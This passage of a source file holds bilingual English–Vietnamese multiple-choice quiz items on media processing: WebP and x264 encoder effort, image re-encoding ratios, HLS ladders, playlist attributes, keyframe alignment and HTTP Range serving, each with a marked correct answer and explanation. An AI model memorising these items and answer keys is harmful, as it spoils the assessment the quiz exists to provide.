            'Các con số tuyệt đối ở đây nhỏ vì file mẫu nhỏ — một clip tổng hợp mười giây không phải video điện thoại dài một phút của người dùng — nhưng HÌNH DẠNG mới là điểm mấu chốt, và nó chỉ tệ hơn với đầu vào thật. Một worker đang xử lý một video thì suốt thời gian đó không phục vụ ảnh được, nên một hàng đợi dùng chung biến "mười người vừa upload video" thành "không ai đổi được avatar suốt mấy phút". Hai loại tải này còn muốn hai kiểu concurrency khác nhau: ảnh thì ngắn và có lợi khi chạy vài cái cùng lúc, video thì dài và mỗi lượt đã tự muốn nhiều luồng. Đó là nửa sau của câu trả lời — ffmpeg mặc định dùng MỌI nhân, và điều đó là sai bên trong một pool, nên hãy truyền <code>-threads</code> tường minh và đặt nó bằng số nhân chia số worker. Hai worker mỗi cái ba luồng trên một máy sáu nhân thì dùng hết công suất và có độ trễ dự đoán được; bốn worker mỗi cái vơ sáu luồng là hai mươi tư luồng tranh nhau sáu nhân, ở đó mọi lượt encode đều lâu hơn mà chẳng cái nào xong sớm hơn. Phương án 1 đọc kích thước file mẫu như thể đó là kích thước production. Phương án 3 nhảy sang phần cứng trước khi kéo cái cần gạt miễn phí (hàng đợi riêng, số luồng đúng). Phương án 4 lộn ngược thứ tự ưu tiên: chính phần ĐUÔI mới lấp đầy worker, và Chương 6 nêu rõ rằng tối ưu trung vị trong khi p99 làm nghẽn hàng đợi là công sức bỏ vào chỗ không ai thấy.',
          ),
        }),

        // q38 · đáp án 2
        mcq({
          prompt: B(
            'Two sweeps on this machine, quality and CRF held fixed within each:' +
              code("WebP q=80  effort=0 →  289 KB   123 ms\n           effort=2 →  269 KB   143 ms\n           effort=4 →  264 KB   188 ms\n           effort=6 →  259 KB   320 ms\n\nx264 crf=23  ultrafast   228 ms      superfast   360 ms\n             veryfast    437 ms      faster      618 ms\n             fast        799 ms      medium      855 ms\n             slow       1316 ms") +
              'What do these two dials have in common, and what does the repo comment "0 = best compression, 6 = fastest" tell you?',
            'Hai lượt quét trên máy này, quality và CRF đều được giữ cố định trong mỗi lượt:' +
              code("WebP q=80  effort=0 →  289 KB   123 ms\n           effort=2 →  269 KB   143 ms\n           effort=4 →  264 KB   188 ms\n           effort=6 →  259 KB   320 ms\n\nx264 crf=23  ultrafast   228 ms      superfast   360 ms\n             veryfast    437 ms      faster      618 ms\n             fast        799 ms      medium      855 ms\n             slow       1316 ms") +
              'Hai cái núm này có gì chung, và câu comment trong kho "0 = nén tốt nhất, 6 = nhanh nhất" nói lên điều gì?',
          ),
          options: [
            B(
              'Both dials trade visual quality for speed, which is why output size drops as encode time rises; the repo comment matches the libvips version originally targeted, so the safest move is to pin that older version instead of editing the parameter.',
              'Cả hai núm đều đánh đổi chất lượng hình ảnh lấy tốc độ, đó là lý do dung lượng giảm khi thời gian tăng; câu comment trong kho khớp với bản libvips cũ nên cách an toàn nhất là ghim phiên bản cũ thay vì đổi tham số.',
            ),
            B(
              'They serve unrelated roles: <code>effort</code> is a WebP-only pass counter while x264 presets pick completely different rate-control algorithms, so the similar timing trend is coincidence; the repo comment accurately describes the preset scale.',
              'Chúng đóng vai trò không liên quan: <code>effort</code> là bộ đếm số lượt nén riêng của WebP còn preset x264 chọn thuật toán điều khiển tốc độ bit khác hẳn, nên xu hướng thời gian giống nhau chỉ là trùng hợp; câu comment mô tả đúng thang preset.',
            ),
            B(
              'Both tune encoder search effort at fixed quality/CRF (WebP 4→6 spends 1.7× CPU for 1.9% fewer bytes). The comment is inverted on sharp 0.35.4 (0 is fastest/largest, 6 slowest/smallest); always time both ends.',
              'Cả hai chỉnh nỗ lực tìm kiếm ở quality/CRF cố định (WebP 4→6 tốn 1,7× CPU giảm 1,9% byte). Comment bị ngược trên sharp 0.35.4 (0 nhanh/to nhất, 6 chậm/nhỏ nhất); hãy bấm giờ hai đầu.',
            ),
            B(
              'Both are encode-latency knobs with no real compression effect; the WebP size shifts only because each pass writes a variable-length header, as the comment states.',
              'Cả hai chỉ là núm chỉnh độ trễ không ảnh hưởng mức nén; dung lượng WebP xê dịch nhẹ chỉ vì mỗi lượt ghi header dài khác nhau đúng như comment mô tả.',
            ),
          ],
          correct: 2,
          explanation: EX(
            'Each encoder gives you two separate dials. <b>Quality</b> (or CRF) sets the target visual fidelity. <b>Effort</b> (or preset) controls how hard the encoder searches for a more efficient representation at that target — spending more CPU for better compression efficiency, with diminishing returns. In the WebP sweep you see both axes directly: going from effort 4 to 6 costs 1.7× the CPU (188 → 320 ms) to save just 1.9% of bytes (264 → 259 KB). In the x264 sweep you see CPU cost rising steeply across presets (228 → 1316 ms); output sizes are intentionally omitted there because at constant CRF on synthetic clips x264 sizes are not strictly monotonic across presets (on this 10 s synthetic clip, <code>veryfast</code> was actually smaller than <code>medium</code>), even though slower presets generally improve compression efficiency on typical video. The repo comment is the other lesson: it claims 0 is best compression and 6 is fastest, while sharp 0.35.4 measures the exact opposite (123 ms / 289 KB at 0 vs 320 ms / 259 KB at 6). Always time both ends instead of trusting comments. Option 1 conflates quality with search effort. Option 2 denies the shared structural role. Option 4 is contradicted by the 11% byte spread across WebP effort 0–6.',
            'Mỗi bộ encode có hai núm độc lập. <b>Quality</b> (hoặc CRF) đặt mức độ trung thực thị giác mong muốn. <b>Effort</b> (hoặc preset) điều khiển mức nỗ lực tìm kiếm của encoder để nén gọn hơn ở mức đích đó — tiêu thêm CPU đổi lấy hiệu quả nén, với lợi ích giảm dần. Ở bảng WebP bạn thấy trực tiếp cả hai vế: đi từ effort 4 lên 6 tốn 1,7 lần CPU (188 → 320 ms) mà chỉ bớt được 1,9% byte (264 → 259 KB). Ở bảng x264 bạn thấy thời gian CPU tăng rất dốc qua các preset (228 → 1316 ms); cột kích thước được cố ý không đưa vào vì ở CRF cố định trên clip tổng hợp, dung lượng x264 không giảm đơn điệu tuyệt đối theo preset (trên clip mẫu 10 giây này, <code>veryfast</code> thậm chí nhỏ hơn <code>medium</code>), dù trên video thực tế các preset chậm hơn nhìn chung nén hiệu quả hơn. Bài học thứ hai nằm ở dòng comment: nó ghi 0 là nén tốt nhất còn 6 là nhanh nhất, trong khi sharp 0.35.4 đo ra ngược hẳn (123 ms / 289 KB ở 0 so với 320 ms / 259 KB ở 6). Luôn bấm giờ hai đầu thay vì tin vào comment. Phương án 1 lẫn lộn quality với nỗ lực tìm kiếm. Phương án 2 phủ nhận điểm chung về cấu trúc. Phương án 4 bị chính khoảng chênh 11% dung lượng từ effort 0 tới 6 bác bỏ.',
          ),
        }),

        // q39 · đáp án 0
        mcq({
          prompt: B(
            'Four files were pushed through the identical pipeline — <code>resize(1200, withoutEnlargement)</code> then <code>webp({ quality: 80, effort: 4 })</code>:' +
              code("photo-4032x3024.jpg   nguồn 7857079 B → webp 270624 B  (tỉ lệ 0.034)\nscreenshot-1600x1000  nguồn  278846 B → webp  86714 B  (tỉ lệ 0.311)\navatar-400.png        nguồn  220468 B → webp  29548 B  (tỉ lệ 0.134)\nalready-small.jpg     nguồn    5871 B → webp   7288 B  (tỉ lệ 1.241)") +
              'What do you do with the last row, and what do you do first?',
            'Bốn file được đẩy qua đúng một pipeline — <code>resize(1200, withoutEnlargement)</code> rồi <code>webp({ quality: 80, effort: 4 })</code>:' +
              code("photo-4032x3024.jpg   nguồn 7857079 B → webp 270624 B  (tỉ lệ 0,034)\nscreenshot-1600x1000  nguồn  278846 B → webp  86714 B  (tỉ lệ 0,311)\navatar-400.png        nguồn  220468 B → webp  29548 B  (tỉ lệ 0,134)\nalready-small.jpg     nguồn    5871 B → webp   7288 B  (tỉ lệ 1,241)") +
              'Bạn làm gì với dòng cuối, và làm gì TRƯỚC?',
          ),
          options: [
            B(
              'The 1.241 row grew 24%, suggesting a "keep original if output is larger" branch — but measure how often it happens on real traffic first: not worth maintaining at 0.3%, but a real saving (and less generation loss) at 15%.',
              'Dòng 1,241 phình thêm 24%, gợi ý thêm nhánh "giữ bản gốc nếu đầu ra to hơn" — nhưng hãy đo tần suất trên lưu lượng thật trước: ở mức 0,3% thì không bõ duy trì, còn ở 15% sẽ tiết kiệm rõ và tránh nén lặp làm xấu ảnh.',
            ),
            B(
              'The 1.241 row means q80 is too aggressive for small images, so the first step is a tiered quality curve — q80 above 1 MP and q65 below — which pushes every ratio under 1.0 without needing any special fallback branch.',
              'Dòng 1,241 cho thấy q80 quá cao với ảnh nhỏ, nên bước đầu là chia bậc quality theo kích thước — q80 trên 1 MP và q65 dưới mức đó — giúp mọi tỉ lệ tụt xuống dưới 1,0 mà không cần nhánh giữ bản gốc nào.',
            ),
            B(
              'A 5,871-byte JPEG is an outlier unrepresentative of normal uploads, so remove it from the benchmark set first and base storage projections on the three realistic rows whose compression ratios all look healthy.',
              'Một file JPEG 5.871 byte là ngoại lệ không đại diện cho lưu lượng bình thường, nên hãy loại nó khỏi bộ benchmark trước rồi dự báo dung lượng dựa trên ba dòng thực tế còn lại vốn đều có tỉ lệ nén đẹp.',
            ),
            B(
              'The ratios show WebP is a poor default for small assets, so route files under 100 KB to PNG and use WebP only above that threshold — a split supported by the two smallest inputs having the two worst ratios.',
              'Các tỉ lệ cho thấy WebP là mặc định kém cho ảnh nhỏ, nên hãy chuyển mọi file dưới 100 KB sang PNG và chỉ dùng WebP trên ngưỡng đó — quy tắc khớp với việc hai đầu vào nhỏ nhất có hai tỉ lệ kém nhất.',
            ),
          ],
          correct: 0,
          explanation: EX(
            'Two things are being tested. First, that you recognise a ratio above 1.0 for what it is: re-encoding a small, already-compressed source spends CPU to produce a bigger file <em>and</em> a worse one, because a second lossy pass faithfully reproduces the first encoder\'s artifacts and adds its own. Second, and more important, the order of operations — measure the frequency before adding the branch. A conditional that fires on 0.3% of uploads is complexity with no return; the same conditional at 15% is a real saving. That number is a property of your traffic, not of the format, which is why the lesson insists on benchmarking your own corpus: the ratios above span 0.034 to 1.241 on four files from the same pipeline, a spread of 36×. Option 2 treats a symptom with a rule that damages the common case; the small file is not badly encoded at q80, it is simply already efficient. Option 3 removes the one file that taught you something — an unrepresentative corpus is one that contains <em>only</em> clean cases. Option 4 draws a rule the data does not support: the avatar is small and compresses to 0.134, and the screenshot is the poor performer at 0.311, so size is not the predictor. Note also that a PNG-versus-WebP claim needs its own measurement, and on this screenshot fixture WebP won comfortably — 86,714 bytes against 409,427 for PNG.',
            'Có hai thứ đang được kiểm. Thứ nhất, bạn có nhận ra một tỉ lệ trên 1,0 đúng bản chất của nó không: encode lại một nguồn nhỏ vốn đã nén là tiêu CPU để sinh ra một file vừa to hơn VỪA tệ hơn, vì một lượt nén mất dữ liệu thứ hai tái tạo trung thành artifact của bộ encode trước rồi cộng thêm artifact của chính nó. Thứ hai, và quan trọng hơn, là THỨ TỰ THAO TÁC — đo tần suất trước khi thêm nhánh. Một câu điều kiện phát tác trên 0,3% số upload là độ phức tạp không có hồi báo; cũng câu điều kiện đó ở mức 15% thì là khoản tiết kiệm thật. Con số ấy là tính chất của LƯU LƯỢNG của bạn, không phải của định dạng, và đó là lý do bài học khăng khăng đòi benchmark trên tập mẫu của chính bạn: các tỉ lệ ở trên trải từ 0,034 tới 1,241 trên bốn file qua cùng một pipeline, tức chênh 36 lần. Phương án 2 chữa triệu chứng bằng một quy tắc làm hại trường hợp phổ biến; file nhỏ đó không hề bị encode tệ ở q80, nó chỉ đơn giản là vốn đã hiệu quả sẵn. Phương án 3 loại đi đúng cái file đã dạy bạn được điều gì đó — một tập mẫu không đại diện là tập mẫu CHỈ chứa các trường hợp sạch. Phương án 4 rút ra một quy tắc mà dữ liệu không ủng hộ: cái avatar thì nhỏ và nén xuống 0,134, còn ảnh chụp màn hình mới là cái kém nhất ở 0,311, nên kích thước không phải yếu tố dự báo. Cũng lưu ý rằng một khẳng định PNG-so-với-WebP cần phép đo riêng của nó, và trên file ảnh chụp màn hình này thì WebP thắng thoải mái — 86.714 byte so với 409.427 của PNG.',
          ),
        }),

        /* ── Chương 7 — streaming (4 câu) ─────────────────────────────────── */

        // q40 · đáp án 3
        mcq({
          prompt: B(
            'A feed shows 10-second clips as plain MP4 files. Someone proposes moving to HLS. A three-rendition ladder was built from a 10-second clip and counted:' +
              code("Progressive MP4  →      1 object ·  3,645,995 B\nHLS ladder       →     19 objects · 8,488,739 B\n(5 segments × 3 renditions + 3 playlists + 1 master)") +
              'What does HLS actually buy here, and what is the object count really telling you?',
            'Một feed hiện các clip 10 giây dưới dạng file MP4 thường. Có người đề xuất chuyển sang HLS. Một bậc thang ba bản đã được dựng từ một clip 10 giây và đếm lại:' +
              code("MP4 progressive  →      1 object ·  3.645.995 B\nbậc thang HLS    →     19 object ·  8.488.739 B\n(5 segment × 3 bản + 3 index + 1 master)") +
              'HLS thật sự mua được gì ở đây, và con số đếm object thật ra đang nói gì?',
          ),
          options: [
            B(
              'It buys much faster startup because the player fetches one 2-second segment instead of downloading the whole MP4; the 19 objects are the price of short segments, so setting <code>-hls_time 10</code> keeps the speedup at a fifth of the objects.',
              'Nó mua được khởi phát nhanh hơn nhiều vì trình phát chỉ tải một segment 2 giây thay vì tải cả file MP4; 19 object là cái giá của segment ngắn, nên đặt <code>-hls_time 10</code> sẽ giữ phần lớn tốc độ với chỉ một phần năm số object.',
            ),
            B(
              'It buys little and costs little: the byte difference is under 3× and object storage bills only by gigabytes stored, so the choice is mostly taste over player libraries.',
              'Không mua được bao nhiêu và cũng chẳng tốn mấy: chênh lệch chưa tới 3 lần còn kho object chỉ tính theo GB lưu trữ, nên chọn cái nào chủ yếu theo sở thích thư viện phát.',
            ),
            B(
              'It buys mid-video seeking: a progressive MP4 forces browsers to download from byte zero before jumping ahead, whereas HLS fetches only the target segment — making the extra object count a structural requirement rather than a real cost.',
              'Nó mua được khả năng tua giữa video: MP4 progressive buộc trình duyệt tải từ byte 0 mới nhảy tới đoạn sau được, còn HLS chỉ tải đúng segment đích — khiến số object tăng thêm là yêu cầu bắt buộc chứ không phải chi phí thừa.',
            ),
            B(
              'Mainly mid-playback bitrate switching, rarely worthwhile on a 10-second clip. Cost: 2.3× bytes, 3 encodes, 19 objects (billed per object/request, scaling with length × rungs), plus a JS player — while <code>+faststart</code> MP4 already seeks.',
              'Chủ yếu là đổi bitrate giữa lúc phát, hiếm khi đáng giá với clip 10 giây. Đổi lại tốn 2,3× byte, 3 lượt encode, 19 object (tính phí theo từng object/request) và player JS — trong khi MP4 <code>+faststart</code> đã tua sẵn.',
            ),
          ],
          correct: 3,
          explanation: EX(
            'A plain MP4 with <code>+faststart</code> already streams progressively: the browser Range-fetches as playback advances, and seeking jumps straight to the target byte range without downloading earlier bytes (which is why option 3 is wrong). For short feed clips, the primary capability HLS adds is adaptive mid-playback bitrate switching — and while a 10-second clip with 2-second segments <em>can</em> technically switch, it rarely pays off once the clip buffers quickly. Meanwhile the measured cost is steep: 2.3× the bytes, three encodes, 19 objects instead of 1, and hls.js outside Safari. That object count matters because storage operations and origin fetches are billed per object and scale multiplicatively (segments × rungs — thousands of objects for a full film). Option 1 misstates startup latency on a short <code>+faststart</code> clip, which also starts from its opening Range response. Option 2 ignores per-object request pricing and player complexity.',
            'Một file MP4 thường có <code>+faststart</code> vốn đã phát dần sẵn: trình duyệt tải theo Range khi phát tới đâu, và khi tua sẽ nhảy thẳng tới khoảng byte đích mà không cần tải đoạn trước (nên phương án 3 sai). Với clip feed ngắn, lợi ích chính mà HLS thêm vào là đổi bitrate thích ứng giữa lúc phát — dù clip 10 giây chia segment 2 giây về mặt kỹ thuật <em>vẫn có thể</em> chuyển bản, điều đó hiếm khi đáng giá vì clip quá ngắn và thường được đệm xong ngay. Đổi lại, chi phí đo được rất lớn: gấp 2,3 lần dung lượng, ba lượt encode, 19 object thay vì 1, cùng hls.js trên mọi trình duyệt ngoài Safari. Số object rất đáng kể vì phí ghi và kéo origin đều tính theo từng object và nhân lên theo thời lượng × số bậc (lên tới hàng nghìn với phim dài). Phương án 1 hiểu sai độ trễ khởi phát của MP4 <code>+faststart</code>, vốn cũng bắt đầu ngay từ phản hồi Range đầu tiên. Phương án 2 bỏ qua chi phí request theo object và gánh nặng thư viện player.',
          ),
        }),

        // q41 · đáp án 2
        mcq({
          prompt: B(
            'This is the master playlist ffmpeg generated for the three-rendition ladder:' +
              code("#EXTM3U\n#EXT-X-VERSION:3\n#EXT-X-STREAM-INF:BANDWIDTH=694095,AVERAGE-BANDWIDTH=629047,RESOLUTION=640x360,CODECS=\"avc1.64001e,mp4a.40.2\"\n0/index.m3u8\n#EXT-X-STREAM-INF:BANDWIDTH=1429551,AVERAGE-BANDWIDTH=1373527,RESOLUTION=854x480,CODECS=\"avc1.64001f,mp4a.40.2\"\n1/index.m3u8\n#EXT-X-STREAM-INF:BANDWIDTH=3202016,AVERAGE-BANDWIDTH=3150879,RESOLUTION=1280x720,CODECS=\"avc1.64001f,mp4a.40.2\"\n2/index.m3u8") +
              'What are <code>BANDWIDTH</code> and <code>CODECS</code> for, and why should you let ffmpeg write them?',
            'Đây là master playlist mà ffmpeg sinh ra cho bậc thang ba bản:' +
              code("#EXTM3U\n#EXT-X-VERSION:3\n#EXT-X-STREAM-INF:BANDWIDTH=694095,AVERAGE-BANDWIDTH=629047,RESOLUTION=640x360,CODECS=\"avc1.64001e,mp4a.40.2\"\n0/index.m3u8\n#EXT-X-STREAM-INF:BANDWIDTH=1429551,AVERAGE-BANDWIDTH=1373527,RESOLUTION=854x480,CODECS=\"avc1.64001f,mp4a.40.2\"\n1/index.m3u8\n#EXT-X-STREAM-INF:BANDWIDTH=3202016,AVERAGE-BANDWIDTH=3150879,RESOLUTION=1280x720,CODECS=\"avc1.64001f,mp4a.40.2\"\n2/index.m3u8") +
              '<code>BANDWIDTH</code> và <code>CODECS</code> để làm gì, và vì sao nên để ffmpeg tự viết chúng?',
          ),
          options: [
            B(
              '<code>BANDWIDTH</code> reports the total stored bytes of a rendition and <code>CODECS</code> is optional analytics metadata; players ignore both and pick streams solely by matching <code>RESOLUTION</code> to the viewport, so hand-written values never break switching.',
              '<code>BANDWIDTH</code> báo tổng dung lượng lưu trữ của một bản còn <code>CODECS</code> là siêu dữ liệu tuỳ chọn cho phân tích; trình phát bỏ qua cả hai và chỉ chọn luồng theo <code>RESOLUTION</code> so với khung nhìn, nên viết tay không bao giờ làm hỏng việc chuyển bản.',
            ),
            B(
              'Both are advisory hints used by the CDN edge to prefetch upcoming segments; editing them by hand only changes prefetch efficiency and never breaks playback.',
              'Cả hai là gợi ý cho biên CDN nạp trước segment kế tiếp; viết tay hai trường này chỉ ảnh hưởng hiệu quả nạp trước chứ không bao giờ làm hỏng việc phát.',
            ),
            B(
              '<code>BANDWIDTH</code> is peak bits/s (with audio) driving ABR — understating it causes rebuffering. <code>CODECS</code> (RFC 6381) lets players skip unsupported streams. Let ffmpeg derive both from the streams it writes.',
              '<code>BANDWIDTH</code> là bitrate đỉnh (gồm âm thanh) cho ABR — khai thấp gây đệm lại. <code>CODECS</code> (RFC 6381) giúp trình phát bỏ qua luồng không giải mã được. Nên để ffmpeg tự suy cả hai từ luồng vừa ghi.',
            ),
            B(
              '<code>BANDWIDTH</code> records average bitrate and <code>AVERAGE-BANDWIDTH</code> records the peak, which is why the first number is larger in all three rows; players switch using the second value and treat the first strictly as a quality-menu label.',
              '<code>BANDWIDTH</code> ghi bitrate trung bình còn <code>AVERAGE-BANDWIDTH</code> ghi bitrate đỉnh, đó là lý do số đầu lớn hơn ở cả ba dòng; trình phát dùng số thứ hai để chuyển bản và chỉ lấy số đầu làm nhãn hiển thị trong menu chất lượng.',
            ),
          ],
          correct: 2,
          explanation: EX(
            'The master playlist is a menu, and these two attributes drive player decisions. <code>BANDWIDTH</code> is the peak bitrate in bits per second (including audio) that the adaptation algorithm compares against measured throughput to choose the highest sustainable rung; understating it causes the player to pick a rendition it cannot sustain and rebuffer. <code>CODECS</code> is an RFC 6381 string: <code>avc1.64001e</code> means H.264 High profile (<code>64</code>), constraint flags <code>00</code>, level 3.0 (<code>1e</code> = 30), and <code>mp4a.40.2</code> is AAC-LC. Players inspect it to skip renditions their decoder cannot handle; a typo makes a player either fail or discard a playable stream. Letting ffmpeg derive both directly from the encoded streams avoids hand-editing mistakes. Option 4 reverses the two fields — here <code>BANDWIDTH</code> is 694,095 vs <code>AVERAGE-BANDWIDTH</code> 629,047, confirming <code>BANDWIDTH</code> is the peak. Options 1 and 2 demote both fields to hints when they are actually core inputs to ABR and decoder selection.',
            'Master playlist là thực đơn, còn hai thuộc tính này trực tiếp chi phối quyết định của trình phát. <code>BANDWIDTH</code> là bitrate đỉnh theo bit/giây (gồm cả âm thanh) mà thuật toán thích ứng so với thông lượng đo được để chọn bậc cao nhất kham nổi; khai thấp khiến trình phát chọn nhầm bản quá sức rồi phải đệm lại. <code>CODECS</code> là chuỗi RFC 6381: <code>avc1.64001e</code> là H.264 profile High (<code>64</code>), cờ ràng buộc <code>00</code>, level 3.0 (<code>1e</code> = 30), còn <code>mp4a.40.2</code> là AAC-LC. Trình phát đọc nó để bỏ qua luồng không giải mã được; viết tay nhầm sẽ khiến trình phát phát lỗi hoặc bỏ phí bản đáng lẽ phát được. Để ffmpeg tự suy cả hai từ luồng vừa encode giúp tránh sai sót thủ công. Phương án 4 đảo ngược hai trường — ở đây <code>BANDWIDTH</code> là 694.095 so với <code>AVERAGE-BANDWIDTH</code> 629.047, chứng tỏ <code>BANDWIDTH</code> là mức đỉnh. Phương án 1 và 2 hạ thấp cả hai xuống thành gợi ý phụ trong khi chúng là đầu vào cốt lõi cho ABR và chọn bộ giải mã.',
          ),
        }),

        // q42 · đáp án 1
        mcq({
          prompt: B(
            'The same clip was encoded twice and its key frames listed:' +
              code("pinned (-g 60 -keyint_min 60 -sc_threshold 0)\n  → keyframe tại: 0.000000  2.000000  4.000000  6.000000  8.000000\n\nfree (encoder chọn)\n  → keyframe tại: 0.000000  8.333333") +
              'Why does the second one break a bitrate ladder, and why does it never break in testing?',
            'Cùng một clip được encode hai lần và các frame khoá được liệt kê:' +
              code("pinned (-g 60 -keyint_min 60 -sc_threshold 0)\n  → keyframe tại: 0.000000  2.000000  4.000000  6.000000  8.000000\n\nfree (bộ encode tự chọn)\n  → keyframe tại: 0.000000  8.333333") +
              'Vì sao bản thứ hai làm hỏng một bậc thang bitrate, và vì sao nó không bao giờ hỏng lúc kiểm thử?',
          ),
          options: [
            B(
              'The free encode has too few keyframes for the HLS muxer to split at all, so ffmpeg emits one giant segment per rendition; it slips past testing because a single-segment stream still plays cleanly from start to finish on any device.',
              'Bản tự do có quá ít keyframe nên bộ cắt HLS không thể tách segment, khiến ffmpeg xuất một segment khổng lồ duy nhất cho mỗi bản; nó lọt qua kiểm thử vì luồng một segment vẫn phát trơn tru từ đầu tới cuối trên mọi thiết bị.',
            ),
            B(
              'ABR renditions need segments aligned to identical keyframe timestamps. Free keyframes let boundaries drift across rungs — causing overlaps, gaps, or stalls on switch — which fast office links hide.',
              'Các bản ABR cần ranh giới segment thẳng hàng ở cùng mốc keyframe. Keyframe tự do làm mốc cắt giữa các bản bị lệch — gây chồng lặp, hụt đoạn hay khựng khi chuyển bản — mà mạng nhanh văn phòng che mất.',
            ),
            B(
              'Disabling scene-cut detection via <code>-sc_threshold 0</code> makes the pinned encode the broken one: forcing keyframes onto a fixed 2-second grid encodes real scene cuts as motion vectors and bloats bitrate, which synthetic test clips hide.',
              'Tắt phát hiện đổi cảnh bằng <code>-sc_threshold 0</code> khiến chính bản ghim mới là bản sai: ép keyframe theo lưới 2 giây cố định làm các cú chuyển cảnh thật bị mã hoá như chuyển động và phình bitrate, điều mà clip mẫu tổng hợp che khuất.',
            ),
            B(
              'Unequal keyframe spacing creates mismatched <code>#EXTINF</code> durations across renditions, causing players to reject the master playlist; single-rendition tests miss it.',
              'Khoảng keyframe lệch tạo các giá trị <code>#EXTINF</code> khác nhau giữa các bản khiến trình phát từ chối master playlist; test một bản sẽ bỏ sót.',
            ),
          ],
          correct: 1,
          explanation: EX(
            'The measurement shows the alignment gap cleanly: pinning (<code>-g 60 -keyint_min 60 -sc_threshold 0</code> at 30 fps) puts keyframes at exactly 0, 2, 4, 6, and 8 seconds, matching <code>-hls_time 2</code>, whereas the free encode put only two keyframes in the clip (0 and 8.33 s). Because HLS segments start at keyframes, letting each rendition pick keyframes independently causes their segment boundaries to land at different timestamps across rungs. When the player switches renditions, segment N of 720p and segment N of 360p cover mismatched time ranges — causing duplicate frames, timeline gaps, discarded buffers, or playback stalls (and if a segmenter forces cuts at fixed times without keyframes, decoding breaks until the next keyframe). Testing on a fast office connection hides it because the player stays on one rung and never switches. Note why <code>-sc_threshold 0</code> is essential: without it, scene changes insert extra keyframes at different spots in different rungs and break alignment again. Option 1 is wrong because the muxer cuts at whatever keyframes exist (producing uneven segments, not always one). Option 3 reverses the tradeoff: slightly lower coding efficiency is the deliberate price of aligned switching. Option 4 invents a strict playlist rejection; players handle varying <code>#EXTINF</code> lengths fine (final segments are routinely shorter).',
            'Phép đo thể hiện rõ vấn đề thẳng hàng: bản ghim (<code>-g 60 -keyint_min 60 -sc_threshold 0</code> ở 30 fps) đặt keyframe đúng các mốc 0, 2, 4, 6 và 8 giây khớp với <code>-hls_time 2</code>, còn bản tự do chỉ có hai keyframe ở 0 và 8,33 giây. Vì segment HLS cắt theo keyframe, để mỗi bản tự chọn vị trí keyframe sẽ khiến ranh giới segment giữa các bản rơi vào các mốc thời gian khác nhau. Khi trình phát chuyển bản, segment thứ N của 720p và của 360p bao hai khoảng thời gian lệch nhau — dẫn tới chồng lặp khung hình, hụt đoạn, phải bỏ bộ đệm hoặc khựng hình (còn nếu ép cắt cứng theo giờ không có keyframe thì mới vỡ giải mã tới keyframe kế). Kiểm thử trên mạng văn phòng nhanh che giấu lỗi này vì trình phát cứ bám mãi một bản và không chuyển. Cần đủ <code>-sc_threshold 0</code> vì nếu thiếu, bộ encode vẫn chèn thêm keyframe ở chỗ đổi cảnh làm các bản lại trôi lệch nhau. Phương án 1 sai vì bộ cắt vẫn cắt tại các keyframe có sẵn chứ không luôn ra một segment. Phương án 3 đảo ngược đánh đổi: hy sinh chút hiệu quả nén là cái giá cố ý để chuyển bản mượt. Phương án 4 bịa ra lỗi từ chối playlist; trình phát vẫn chấp nhận độ dài <code>#EXTINF</code> thay đổi.',
          ),
        }),

        // q43 · đáp án 3
        mcq({
          prompt: B(
            'A custom Express route serves video for a private-file feature. Playback starts fine, but seeking makes the browser re-download from the beginning and buffer for tens of seconds. The network tab shows <code>200</code> where you expected something else. What is missing?',
            'Một route Express tự viết phục vụ video cho tính năng file riêng tư. Việc phát bắt đầu thì ổn, nhưng tua thì làm trình duyệt tải lại từ đầu và đệm hàng chục giây. Tab network hiện <code>200</code> ở chỗ bạn mong đợi một thứ khác. Thiếu cái gì?',
          ),
          options: [
            B(
              'The <code>Content-Length</code> header: without it the browser cannot calculate byte offsets for a seek target so it restarts from byte zero; adding it allows the existing <code>200</code> response to resume cleanly in place without changing status codes.',
              'Header <code>Content-Length</code>: thiếu nó trình duyệt không tính được offset byte cho điểm tua nên tải lại từ byte 0; chỉ cần bổ sung header này là phản hồi <code>200</code> hiện tại tự tiếp tục tại chỗ mà không cần đổi mã trạng thái.',
            ),
            B(
              'The <code>+faststart</code> flag on the MP4: the route itself is fine, and the browser re-downloads from zero only because the <code>moov</code> atom sits at the tail; remuxing the file fixes seeking regardless of the HTTP status code.',
              'Cờ <code>+faststart</code> trên file MP4: bản thân route không có lỗi, trình duyệt tải lại từ đầu chỉ vì atom <code>moov</code> nằm ở đuôi file; remux lại file sẽ sửa xong việc tua bất kể mã trạng thái HTTP là gì.',
            ),
            B(
              'A <code>Cache-Control: immutable</code> header: without it the browser revalidates on every seek and discards its media buffer, looking like a full re-download; object storage attaches this header automatically while custom Express routes do not.',
              'Header <code>Cache-Control: immutable</code>: thiếu nó trình duyệt kiểm tra lại mỗi lần tua và vứt bộ đệm media đi, tạo cảm giác tải lại từ đầu; kho object gắn sẵn header này còn route Express tự viết thì không.',
            ),
            B(
              'HTTP Range support: advertise <code>Accept-Ranges: bytes</code>, answer <code>Range</code> headers with <code>206 Partial Content</code> plus <code>Content-Range: bytes start-end/size</code>, and stream only that slice — unlike object storage, custom routes must implement this.',
              'Hỗ trợ HTTP Range: gửi <code>Accept-Ranges: bytes</code>, trả lời yêu cầu có <code>Range</code> bằng <code>206 Partial Content</code> kèm <code>Content-Range: bytes start-end/size</code> và chỉ stream đúng lát cắt đó — khác kho object, route tự viết phải tự cài đặt.',
            ),
          ],
          correct: 3,
          explanation: EX(
            'Seeking in a browser is implemented as an HTTP Range request, and the server has to hold up its end of that protocol in two places. First it must advertise the capability with <code>Accept-Ranges: bytes</code>, or the client will not try. Second, when a request arrives carrying <code>Range: bytes=…</code>, the response must be <code>206</code> with a <code>Content-Range</code> naming the slice and the total size, and the body must be exactly that slice. The status code is the part that gets skipped, and it is the one that causes the confusing symptom: a <code>200</code> means "here is the entire representation", so a browser that receives a partial body under a <code>200</code> concludes the file is that short or that it is malformed, and the failure looks like corruption rather than like a missing feature. This is one of the things you get for free from object storage and lose the moment you put a private-file route in front of it. Option 1 is necessary but not sufficient — the previous question\'s progressive playback already had a length and still needs Range for seeking. Option 2 describes a real and adjacent bug (Chapter 3), but it produces a slow <em>start</em>, not a seek that re-downloads, and the network tab would not show the tell-tale <code>200</code>. Option 3 confuses caching with partial transfer; an immutable header helps repeat visits and does nothing for a seek within one playback.',
